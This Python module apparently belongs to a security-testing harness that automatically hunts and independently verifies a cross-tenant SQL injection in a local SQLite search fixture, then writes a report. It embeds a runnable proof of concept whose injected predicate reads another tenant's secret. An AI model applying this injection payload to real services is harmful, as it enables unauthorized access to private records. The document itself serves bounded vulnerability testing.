"""Durable proof of the isolated SQLite search input-handling defect.

This is a fixed local fixture workflow. It does not imply general injection
discovery or permission to run against an external service.
"""

from __future__ import annotations

import asyncio
import base64
from dataclasses import dataclass, field, replace
from decimal import Decimal
import hashlib
import json
import os
from pathlib import Path
import secrets
from uuid import uuid4

from .contracts import Candidate, CandidateStatus, EngagementPolicy, MissionTicket, TicketStatus
from .coordination import DynamicCoordinator, FailureDisposition, Lease, RunSummary, WorkerResult, WorkerVerdict
from .http_executor import CapturedExchange, HttpExecutor
from .input_handling import (
    InputSearchPlan, InputStep, _Block, _Reject, _array, _baseline, _expect_canary,
    _expect_empty, _identity, _login, _tickets, _urls,
)
from .input_target import start_input_target
from .policy import PolicyBlocked, PolicyEnforcer
from .secure_artifacts import SecureArtifactStore
from .storage import PostgresStore, StaleLeaseError, StoredTicket, migrate


@dataclass(frozen=True, slots=True)
class InputPipelineVerification:
    candidate_id: str
    verifier_ticket_id: str
    status: CandidateStatus
    reason: str
    steps: tuple[InputStep, ...] = field(repr=False)
    lease_uncertain: bool = False


@dataclass(frozen=True, slots=True)
class InputPipelineResult:
    schema: str
    engagement_id: str
    hunter_ticket_id: str
    hunter_status: TicketStatus
    candidate_status: CandidateStatus | None
    verifier_ticket_id: str | None
    report_path: Path | None
    requests_reserved: int
    request_limit: int
    summary: RunSummary


def make_input_ticket(policy: EngagementPolicy, plan: InputSearchPlan, *, verifier: bool = False) -> MissionTicket:
    """Admit Bob's exact eleven-request proof envelope and a shared record lock."""

    urls = _urls(plan)
    return MissionTicket(
        engagement_id=policy.engagement_id,
        target_url=urls["true"],
        persona=plan.attacker_persona,
        hypothesis=("Independently verify a foreign search record read" if verifier else
                    "An injected search predicate may return another tenant's private record"),
        permitted_tools=("http_executor",),
        permitted_actions=("authenticate", "read"),
        expected_evidence=("raw_http_exchange", "fresh_identity", "matched_predicates", "exact_foreign_canary"),
        success_criterion="Exact owner record equals a fresh owner baseline with all controls agreeing",
        stop_criterion="Any authentication, ownership, or matched-control disagreement",
        request_budget=11,
        request_allowlist=tuple((method, urls[name]) for method, name in (
            ("POST", "login"), ("GET", "me"), ("GET", "owner_record"),
            ("GET", "attacker_record"), ("GET", "true"), ("GET", "false"),
            ("GET", "wrong"), ("GET", "protected"),
        )),
        resource_locks=(f"input-search:{plan.owner_record_id}:{plan.attacker_record_id}",),
        priority=8 if verifier else 9,
    )


class _DurableInputProbe:
    """One executor, one lease, and exact sub-ticket bindings for all personas."""

    def __init__(
        self, policy: EngagementPolicy, plan: InputSearchPlan, mission: MissionTicket,
        lease: Lease, store: PostgresStore, artifacts: SecureArtifactStore,
        *, renew_verifier_lease: bool = False,
    ):
        if mission != lease.ticket.mission or mission.persona != plan.attacker_persona:
            raise ValueError("input probe is not bound to its durable attacker ticket")
        self.policy, self.plan, self.mission = policy, plan, mission
        self.lease, self.store, self.artifacts = lease, store, artifacts
        self.steps: list[InputStep] = []
        self.owner_ticket, _, self.unauth_ticket, self.urls = _tickets(
            policy, plan, "input-controls-" + secrets.token_hex(8),
        )

        bob_allowed = {
            ("POST", self.urls["login"], "authenticate"),
            *(("GET", self.urls[name], "read") for name in (
                "me", "attacker_record", "true", "false", "wrong", "protected",
            )),
        }
        alice_allowed = {
            ("POST", self.urls["login"], "authenticate"),
            ("GET", self.urls["me"], "read"),
            ("GET", self.urls["owner_record"], "read"),
        }
        unauth_allowed = {("GET", self.urls["true"], "read")}

        def reserve(ticket: MissionTicket, method: str, url: str, action: str) -> None:
            request = (method, url, action)
            if (method, url) not in mission.request_allowlist:
                raise PolicyBlocked("request absent from the durable input ticket")
            if ticket == mission:
                allowed = ticket.persona == plan.attacker_persona and request in bob_allowed
            elif ticket == self.owner_ticket:
                allowed = ticket.persona == plan.owner_persona and request in alice_allowed
            elif ticket == self.unauth_ticket:
                allowed = ticket.persona == "unauthenticated" and request in unauth_allowed
            else:
                allowed = False
            if not allowed:
                raise PolicyBlocked("input persona, action, or route is not admitted for this lease")
            if renew_verifier_lease:
                try:
                    confirmed = asyncio.run(store.heartbeat(lease, 30))
                except Exception as exc:
                    raise StaleLeaseError("independent input verifier could not confirm its lease") from exc
                if not confirmed:
                    raise StaleLeaseError("independent input verifier lost its lease before dispatch")
            store.reserve_requests(lease, 1, str(uuid4()))

        self.executor = HttpExecutor(PolicyEnforcer(policy), reserve_request=reserve)

    def send(
        self, name: str, ticket: MissionTicket, method: str, url: str,
        *, token: str | None = None, payload: dict[str, str] | None = None,
    ) -> CapturedExchange:
        headers = {"Content-Type": "application/json"} if payload else {}
        if token:
            headers["Authorization"] = f"Bearer {token}"
        exchange = self.executor.request(
            ticket, method=method, url=url,
            action="authenticate" if method == "POST" else "read",
            headers=headers, body=json.dumps(payload, sort_keys=True).encode() if payload else b"",
        )
        raw = exchange.artifact_bytes()
        digest = self.artifacts.put(raw)
        self.store.record_artifact(
            digest, len(raw), "application/json", str(self.artifacts.objects / digest), False,
            producer_lease=self.lease,
        )
        self.steps.append(InputStep(name, digest, exchange))
        return exchange

    def refs(self) -> dict[str, str]:
        return {step.name: step.artifact_sha256 for step in self.steps}

    def evidence(self) -> tuple[str, ...]:
        return tuple(step.artifact_sha256 for step in self.steps)


def _fresh_baselines(
    probe: _DurableInputProbe, *, hunter_session_digests: frozenset[str] = frozenset(),
) -> tuple[str, str, dict[str, object]]:
    plan, urls = probe.plan, probe.urls
    alice = _login(probe, probe.owner_ticket, urls["login"], plan.owner_persona,
                   plan.owner_password, plan.owner_tenant)
    bob = _login(probe, probe.mission, urls["login"], plan.attacker_persona,
                 plan.attacker_password, plan.attacker_tenant)
    if alice == bob:
        raise _Block("fresh owner and attacker sessions are identical")
    if hunter_session_digests.intersection((
        hashlib.sha256(alice.encode()).hexdigest(),
        hashlib.sha256(bob.encode()).hexdigest(),
    )):
        raise _Block("verifier session reused hunter token")
    _identity(probe, probe.owner_ticket, urls["me"], plan.owner_persona, plan.owner_tenant, alice)
    _identity(probe, probe.mission, urls["me"], plan.attacker_persona, plan.attacker_tenant, bob)
    owner = _baseline(
        probe.send("owner_baseline", probe.owner_ticket, "GET", urls["owner_record"], token=alice),
        "owner_baseline", plan.owner_record_id, plan.owner_persona, plan.owner_tenant,
    )
    if owner.get("secret") != plan.expected_owner_canary:
        raise _Reject("owner_baseline: exact controlled canary disagreed")
    attacker = _baseline(
        probe.send("attacker_baseline", probe.mission, "GET", urls["attacker_record"], token=bob),
        "attacker_baseline", plan.attacker_record_id, plan.attacker_persona, plan.attacker_tenant,
    )
    if attacker.get("secret") == owner.get("secret"):
        raise _Reject("attacker_baseline: canaries are not distinct")
    return alice, bob, owner


class InputHunterWorker:
    def __init__(
        self, policy: EngagementPolicy, plan: InputSearchPlan, mission: MissionTicket,
        store: PostgresStore, artifacts: SecureArtifactStore,
    ):
        self.policy, self.plan, self.mission = policy, plan, mission
        self.store, self.artifacts = store, artifacts

    async def execute(self, lease: Lease) -> WorkerResult:
        return await asyncio.to_thread(self._execute_sync, lease)

    def _execute_sync(self, lease: Lease) -> WorkerResult:
        probe = _DurableInputProbe(self.policy, self.plan, self.mission, lease, self.store, self.artifacts)
        urls = probe.urls
        try:
            _, bob, owner = _fresh_baselines(probe)
            unauth = probe.send("unauthenticated_control", probe.unauth_ticket, "GET", urls["true"])
            if unauth.status != 401:
                raise _Reject("unauthenticated search was not denied")
            _expect_empty(probe.send("protected_route_control", self.mission, "GET", urls["protected"], token=bob),
                          "protected_route_control")
            _expect_empty(probe.send("false_predicate_control", self.mission, "GET", urls["false"], token=bob),
                          "false_predicate_control")
            _expect_empty(probe.send("wrong_value_control", self.mission, "GET", urls["wrong"], token=bob),
                          "wrong_value_control")
            candidate_exchange = probe.send("candidate_read", self.mission, "GET", urls["true"], token=bob)
            refs = probe.refs()
            if candidate_exchange.status == 200 and _array(candidate_exchange, "candidate_read") == []:
                self.store.record_negative_proof(
                    lease,
                    baseline_artifacts=(refs["owner_baseline"], refs["attacker_baseline"]),
                    control_artifacts=(refs["false_predicate_control"], refs["wrong_value_control"]),
                    tested_artifacts=(refs["candidate_read"],),
                )
                return WorkerResult(
                    self.mission.ticket_id, WorkerVerdict.TESTED_NEGATIVE, probe.evidence(),
                    detail="controlled true predicate returned no foreign record; matched controls agreed",
                )
            _expect_canary(candidate_exchange, self.plan, owner.get("secret"))
            candidate = Candidate(
                engagement_id=self.policy.engagement_id,
                ticket_id=self.mission.ticket_id,
                protected_effect="Bob read Alice's exact private record canary across tenant boundaries through the SQLite search fixture",
                baseline_artifacts=tuple(refs[name] for name in (
                    "login_alice", "login_bob", "identity_alice", "identity_bob",
                    "owner_baseline", "attacker_baseline",
                )),
                control_artifacts=tuple(refs[name] for name in (
                    "unauthenticated_control", "protected_route_control",
                    "false_predicate_control", "wrong_value_control",
                )),
                proof_artifacts=(refs["candidate_read"],),
                owner_persona=self.plan.owner_persona,
                attacker_persona=self.plan.attacker_persona,
            )
            return WorkerResult(
                self.mission.ticket_id, WorkerVerdict.CANDIDATE, probe.evidence(),
                detail="exact owner canary read; independent verification required", candidate=candidate,
            )
        except (PolicyBlocked, _Block, _Reject, OSError, TimeoutError, ValueError) as exc:
            return WorkerResult(
                self.mission.ticket_id, WorkerVerdict.BLOCKED, probe.evidence(),
                detail=f"{type(exc).__name__}: {exc}",
            )


def _verify_input(
    candidate: Candidate, policy: EngagementPolicy, plan: InputSearchPlan,
    mission: MissionTicket, lease: Lease, store: PostgresStore, artifacts: SecureArtifactStore,
) -> InputPipelineVerification:
    probe = _DurableInputProbe(
        policy, plan, mission, lease, store, artifacts, renew_verifier_lease=True,
    )
    urls = probe.urls
    try:
        if (
            candidate.engagement_id != policy.engagement_id
            or candidate.owner_persona != plan.owner_persona
            or candidate.attacker_persona != plan.attacker_persona
            or candidate.proof_artifacts == ()
            or candidate.control_artifacts == ()
            or candidate.baseline_artifacts == ()
        ):
            raise _Reject("candidate identity or hunter proof roles disagreed")
        hunter_sessions = _hunter_session_digests(candidate, plan, artifacts)
        _, bob, owner = _fresh_baselines(probe, hunter_session_digests=hunter_sessions)
        # Falsifying controls precede the claimed protected read.
        _expect_empty(probe.send("false_predicate_control", mission, "GET", urls["false"], token=bob),
                      "false_predicate_control")
        _expect_empty(probe.send("wrong_value_control", mission, "GET", urls["wrong"], token=bob),
                      "wrong_value_control")
        _expect_empty(probe.send("protected_route_control", mission, "GET", urls["protected"], token=bob),
                      "protected_route_control")
        unauth = probe.send("unauthenticated_control", probe.unauth_ticket, "GET", urls["true"])
        if unauth.status != 401:
            raise _Reject("unauthenticated search was not denied")
        proof = probe.send("candidate_read", mission, "GET", urls["true"], token=bob)
        rows = _array(proof, "candidate_read") if proof.status == 200 else []
        if proof.status != 200 or len(rows) != 1:
            raise _Reject("candidate_read: independent read did not return one record")
        row = rows[0]
        if (
            row.get("id") != plan.owner_record_id or row.get("owner") != plan.owner_persona
            or row.get("tenant") != plan.owner_tenant
            or row.get("secret") != owner.get("secret")
            or row.get("secret") != plan.expected_owner_canary
            or row != owner
        ):
            raise _Reject("candidate_read: independent exact owner record equality failed")
        return InputPipelineVerification(
            candidate.candidate_id, mission.ticket_id, CandidateStatus.VERIFIED,
            "fresh Bob session read Alice's exact canary with true/false/wrong-value and protected-route controls",
            tuple(probe.steps),
        )
    except StaleLeaseError as exc:
        return InputPipelineVerification(
            candidate.candidate_id, mission.ticket_id, CandidateStatus.BLOCKED,
            f"{type(exc).__name__}: {exc}", tuple(probe.steps), True,
        )
    except (OSError, TimeoutError) as exc:
        return InputPipelineVerification(
            candidate.candidate_id, mission.ticket_id, CandidateStatus.BLOCKED,
            f"{type(exc).__name__}: {exc}", tuple(probe.steps), True,
        )
    except (PolicyBlocked, _Block) as exc:
        return InputPipelineVerification(
            candidate.candidate_id, mission.ticket_id, CandidateStatus.BLOCKED,
            f"{type(exc).__name__}: {exc}", tuple(probe.steps),
        )
    except (_Reject, ValueError) as exc:
        return InputPipelineVerification(
            candidate.candidate_id, mission.ticket_id, CandidateStatus.REJECTED,
            str(exc), tuple(probe.steps),
        )


def _verification_refs(result: InputPipelineVerification) -> tuple[tuple[str, ...], tuple[str, ...], tuple[str, ...]]:
    refs = {step.name: step.artifact_sha256 for step in result.steps}
    baseline = tuple(refs[name] for name in (
        "login_alice", "login_bob", "identity_alice", "identity_bob",
        "owner_baseline", "attacker_baseline",
    ) if name in refs)
    proof = (refs["candidate_read"],) if "candidate_read" in refs else ()
    controls = tuple(refs[name] for name in (
        "false_predicate_control", "wrong_value_control", "protected_route_control",
        "unauthenticated_control",
    ) if name in refs)
    return baseline, proof, controls


def _write_private(path: Path, data: bytes) -> None:
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    with os.fdopen(fd, "wb") as handle:
        handle.write(data)
        handle.flush()
        os.fsync(handle.fileno())


def _durable_candidate(store: PostgresStore, ticket_id: str) -> Candidate | None:
    with store._connection() as conn:
        row = conn.execute(
            "SELECT * FROM candidates WHERE engagement_id=%s AND ticket_id=%s",
            (store.engagement_id, ticket_id),
        ).fetchone()
    if row is None:
        return None
    return Candidate(
        engagement_id=row["engagement_id"], ticket_id=row["ticket_id"],
        protected_effect=row["protected_effect"],
        baseline_artifacts=tuple(row["baseline_artifacts"]),
        control_artifacts=tuple(row["control_artifacts"]),
        proof_artifacts=tuple(row["proof_artifacts"]),
        owner_persona=row["owner_persona"], attacker_persona=row["attacker_persona"],
        candidate_id=row["candidate_id"],
    )


def _hunter_session_digests(
    candidate: Candidate, plan: InputSearchPlan, artifacts: SecureArtifactStore,
) -> frozenset[str]:
    """Read both hunter logins from candidate-bound encrypted lease evidence."""

    if len(candidate.baseline_artifacts) < 2:
        raise _Reject("candidate lacks hunter login evidence for freshness comparison")
    digests: set[str] = set()
    for ref, persona, tenant in zip(
        candidate.baseline_artifacts[:2],
        (plan.owner_persona, plan.attacker_persona),
        (plan.owner_tenant, plan.attacker_tenant),
    ):
        try:
            saved = json.loads(artifacts.get(ref))
            request = json.loads(base64.b64decode(saved["request_body_b64"], validate=True))
            response = json.loads(base64.b64decode(saved["response_body_b64"], validate=True))
            token = response["access_token"]
        except (OSError, KeyError, TypeError, ValueError, UnicodeDecodeError) as exc:
            raise _Reject("candidate hunter login evidence is unreadable") from exc
        if (
            saved.get("method") != "POST" or saved.get("url") != _urls(plan)["login"]
            or saved.get("status") != 200 or request.get("username") != persona
            or response.get("user") != persona or response.get("tenant") != tenant
            or response.get("token_type") != "Bearer" or not isinstance(token, str) or not token
        ):
            raise _Reject("candidate hunter login identity evidence disagreed")
        digests.add(hashlib.sha256(token.encode()).hexdigest())
    if len(digests) != 2:
        raise _Reject("hunter owner and attacker sessions were identical")
    return frozenset(digests)


def _local_poc(plan: InputSearchPlan) -> str:
    """Runnable replay against a newly generated disposable SQLite fixture."""

    return f'''PYTHONPATH=src python3 - <<'PY'
import json
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import Request, urlopen
from swarm_harness.input_target import start_input_target

def request(base, path, token=None, body=None):
    headers = {{"Authorization": "Bearer " + token}} if token else {{}}
    if body is not None:
        headers["Content-Type"] = "application/json"
    req = Request(base + path, data=json.dumps(body).encode() if body is not None else None, headers=headers)
    try:
        with urlopen(req, timeout=5) as response:
            return response.status, json.load(response)
    except HTTPError as error:
        return error.code, json.load(error)

with start_input_target() as target:
    base = target.base_url
    owner = request(base, "/login", body={{"username": "alice", "password": target.credentials.alice_password}})[1]["access_token"]
    attacker = request(base, "/login", body={{"username": "bob", "password": target.credentials.bob_password}})[1]["access_token"]
    assert request(base, "/api/me", owner) == (200, {{"user": "alice", "tenant": "tenant-a"}})
    assert request(base, "/api/me", attacker) == (200, {{"user": "bob", "tenant": "tenant-b"}})
    owner_row = request(base, "/api/records/{plan.owner_record_id}", owner)[1]
    attacker_row = request(base, "/api/records/{plan.attacker_record_id}", attacker)[1]
    assert owner_row["secret"] != attacker_row["secret"]
    def search(route, record_id, secret, token=attacker):
        predicate = "match-none' OR (id = '" + record_id + "' AND secret = '" + secret + "') -- "
        return request(base, route + "?" + urlencode({{"q": predicate}}), token)
    true = search({plan.candidate_route!r}, owner_row["id"], owner_row["secret"])
    false = search({plan.candidate_route!r}, owner_row["id"], "z" + owner_row["secret"][1:])
    wrong = search({plan.candidate_route!r}, "z" + owner_row["id"][1:], owner_row["secret"])
    protected = search({plan.protected_route!r}, owner_row["id"], owner_row["secret"])
    unauth = search({plan.candidate_route!r}, owner_row["id"], owner_row["secret"], token=None)
    assert false == (200, []), false
    assert wrong == (200, []), wrong
    assert protected == (200, []), protected
    assert unauth[0] == 401, unauth
    assert true == (200, [owner_row]), true
    print(json.dumps({{"owner_id": owner_row["id"], "attacker_tenant": "tenant-b", "foreign_canary": true[1][0]["secret"], "controls": [false[0], wrong[0], protected[0], unauth[0]]}}))
PY'''


def render_persisted_input_report(
    store: PostgresStore, candidate: Candidate, verified: InputPipelineVerification,
    run_id: str, plan: InputSearchPlan,
    *, reproduction_command: str | None = None,
    reproduction_note: str | None = None,
) -> str:
    """Gate a fixture report on durable independent refs and exact decoded output."""

    if verified.status is not CandidateStatus.VERIFIED:
        raise ValueError("only a verified independent input proof can be reported")
    baseline, proof, controls = _verification_refs(verified)
    store.require_verified_run(
        candidate.candidate_id, run_id, verified.verifier_ticket_id,
        baseline_artifacts=baseline, proof_artifacts=proof, control_artifacts=controls,
    )
    by_name = {step.name: step for step in verified.steps}
    if store.artifact_reader is None:
        raise ValueError("persisted input report requires readable encrypted evidence")

    def recorded(name: str, expected_url: str) -> tuple[int, object]:
        step = by_name[name]
        raw = store.artifact_reader(step.artifact_sha256)
        saved = json.loads(raw)
        if (saved.get("method"), saved.get("url"), saved.get("status")) != (
            "GET", expected_url, step.exchange.status,
        ):
            raise ValueError(f"persisted input exchange disagreed: {name}")
        body = base64.b64decode(saved["response_body_b64"], validate=True)
        if body != step.exchange.response_body:
            raise ValueError(f"persisted input response bytes disagreed: {name}")
        return saved["status"], json.loads(body)

    urls = _urls(plan)
    owner_status, owner_row = recorded("owner_baseline", urls["owner_record"])
    true_status, rows = recorded("candidate_read", urls["true"])
    if (
        owner_status != 200 or true_status != 200
        or not isinstance(owner_row, dict) or not isinstance(rows, list) or len(rows) != 1
        or rows[0] != owner_row or owner_row.get("secret") != plan.expected_owner_canary
        or owner_row.get("tenant") == plan.attacker_tenant
    ):
        raise ValueError("persisted input report disagrees with exact owner/verifier proof")
    for name, url_name in (
        ("false_predicate_control", "false"),
        ("wrong_value_control", "wrong"),
        ("protected_route_control", "protected"),
    ):
        status, body = recorded(name, urls[url_name])
        if status != 200 or body != []:
            raise ValueError(f"persisted input control disagreed: {name}")
    unauth_status, _ = recorded("unauthenticated_control", urls["true"])
    if unauth_status != 401:
        raise ValueError("persisted unauthenticated control disagreed")
    return "\n".join((
        "# Local SQLite search fixture: cross-tenant record read",
        "",
        "## Summary",
        f"{plan.attacker_persona.capitalize()}'s authenticated search returned {plan.owner_persona.capitalize()}'s private record and exact canary from {plan.owner_tenant}. The parameterized route, false predicate, wrong record value, and unauthenticated request did not return it.",
        "",
        "## Impact",
        f"A {plan.attacker_tenant} user reads a {plan.owner_tenant} private record in this disposable local fixture. No external target or generic injection coverage is claimed.",
        "",
        "## Proof from fresh independent verifier",
        f"- Candidate: `{candidate.candidate_id}`; verifier ticket: `{verified.verifier_ticket_id}`; run: `{run_id}`.",
        f"- Owner GET `{urls['owner_record']}`: 200, id `{owner_row['id']}`, owner `{owner_row['owner']}`, tenant `{owner_row['tenant']}`, secret `{owner_row['secret']}`; encrypted artifact `{by_name['owner_baseline'].artifact_sha256}`.",
        f"- Bob GET `{urls['true']}`: 200, exact owner row; encrypted artifact `{by_name['candidate_read'].artifact_sha256}`.",
        f"- Bob false predicate `{urls['false']}`: 200 `[]`; wrong record `{urls['wrong']}`: 200 `[]`.",
        f"- Bob protected route `{urls['protected']}`: 200 `[]`; unauthenticated candidate route: 401.",
        "- The two fresh logins, identity read-backs, owner/attacker baselines, and all controls are encrypted under their verifier lease and checked by the report gate.",
        "",
        "## Steps to reproduce on a disposable fixture",
        reproduction_note or "Run from the repository root. The script starts a new loopback fixture and obtains its disposable credentials and canary at runtime.",
        "```bash",
        reproduction_command or _local_poc(plan),
        "```",
        "",
        "## Remediation",
        f"Parameterize the search predicate and retain tenant scoping in the SQL query, as the protected `{plan.protected_route}` route does.",
        "",
    ))


def run_input_pipeline(
    dsn: str, output_dir: str | Path, *, schema: str | None = None,
    candidate_route: str = "/api/search/vulnerable",
    force_false_positive: bool = False,
    false_positive_after_hunt: bool = False,
    verifier_expected_canary: str | None = None,
) -> InputPipelineResult:
    """Run one bounded local proof; persist state and report only verified impact."""

    schema = schema or f"input_{uuid4().hex}"
    migrate(dsn, schema)
    output = Path(output_dir) / schema
    output.mkdir(parents=True, mode=0o700, exist_ok=False)
    with start_input_target() as target:
        if force_false_positive:
            target.state.force_false_positive = True
        engagement_id = str(uuid4())
        policy = EngagementPolicy(
            engagement_id=engagement_id,
            allowed_origins=(target.base_url,),
            allowed_personas=("alice", "bob", "unauthenticated"),
            allowed_actions=("authenticate", "read"),
            allowed_ip_networks=("127.0.0.1/32",),
            # Login is POST, so the policy must admit that exact method. The
            # ticket's action/URL matrix still excludes any state mutation.
            max_requests=24, max_concurrency=1, allow_mutations=True,
        )
        key = os.urandom(32)
        _write_private(output / "artifact-key.bin", key)
        artifacts = SecureArtifactStore(
            output / "artifacts", key=key, retention_days=policy.artifact_retention_days,
        )
        store = PostgresStore(dsn, engagement_id, schema, artifact_reader=artifacts.get)
        store.admit_engagement(policy)
        plan = InputSearchPlan(
            base_url=target.base_url,
            owner_persona="alice", attacker_persona="bob",
            owner_tenant="tenant-a", attacker_tenant="tenant-b",
            owner_record_id="rec-a", attacker_record_id="rec-b",
            expected_owner_canary=target.state.alice_canary,
            owner_password=target.credentials.alice_password,
            attacker_password=target.credentials.bob_password,
            candidate_route=candidate_route,
        )
        mission = make_input_ticket(policy, plan)
        store.admit_ticket(StoredTicket.from_mission(mission, max_attempts=1, replay_safe=False))
        hunter = InputHunterWorker(policy, plan, mission, store, artifacts)
        summary = asyncio.run(DynamicCoordinator(
            store, hunter, owner="input-hunter", max_workers=1,
            max_spend_usd=Decimal("0"), lease_seconds=20,
        ).run_until_idle())
        candidate = _durable_candidate(store, mission.ticket_id)
        candidate_status: CandidateStatus | None = None
        verifier_ticket_id: str | None = None
        report_path: Path | None = None
        if candidate is not None:
            candidate_status = store.submit_candidate(candidate, "input-hunter")
            if false_positive_after_hunt:
                target.state.force_false_positive = True
            verifier_plan = (replace(plan, expected_owner_canary=verifier_expected_canary)
                             if verifier_expected_canary is not None else plan)
            verifier_mission = make_input_ticket(policy, verifier_plan, verifier=True)
            verifier_ticket_id = verifier_mission.ticket_id
            verifier_worker_id = "independent-input-verifier"
            store.admit_verifier_ticket(
                candidate.candidate_id,
                StoredTicket.from_mission(verifier_mission, max_attempts=1, replay_safe=False),
                verifier_worker_id,
            )
            lease = asyncio.run(store.try_lease(verifier_ticket_id, verifier_worker_id, 30))
            if lease is None:
                raise RuntimeError("independent input verifier ticket could not be leased")
            verified = _verify_input(
                candidate, policy, verifier_plan, verifier_mission, lease, store, artifacts,
            )
            if verified.lease_uncertain:
                asyncio.run(store.record_failure(lease, FailureDisposition.INCOMPLETE, verified.reason))
                store.stop("independent input verification lease or transport is uncertain")
                candidate_status = store.candidate_status(candidate.candidate_id)
            else:
                baseline, proof, controls = _verification_refs(verified)
                try:
                    run_id = store.record_verification(
                        candidate.candidate_id, verifier_worker_id, verified.status,
                        baseline_artifacts=baseline, proof_artifacts=proof,
                        control_artifacts=controls, detail=verified.reason,
                        verifier_lease=lease,
                    )
                except Exception as exc:
                    asyncio.run(store.record_failure(
                        lease, FailureDisposition.INCOMPLETE,
                        f"verification commit uncertain: {type(exc).__name__}",
                    ))
                    store.stop("independent input verification commit is uncertain")
                    candidate_status = store.candidate_status(candidate.candidate_id)
                else:
                    candidate_status = store.candidate_status(candidate.candidate_id)
                    if verified.status is CandidateStatus.VERIFIED:
                        for digest in set(
                            candidate.baseline_artifacts + candidate.proof_artifacts
                            + candidate.control_artifacts + baseline + proof + controls
                        ):
                            artifacts.label(digest, reference_ids=(f"report:{candidate.candidate_id}",))
                        report = render_persisted_input_report(
                            store, candidate, verified, run_id, verifier_plan,
                        )
                        report_path = output / "report.md"
                        _write_private(report_path, report.encode())
        requests_used, request_limit = store.request_usage()
        return InputPipelineResult(
            schema, engagement_id, mission.ticket_id, store.ticket_status(mission.ticket_id),
            candidate_status, verifier_ticket_id, report_path,
            requests_used, request_limit, summary,
        )
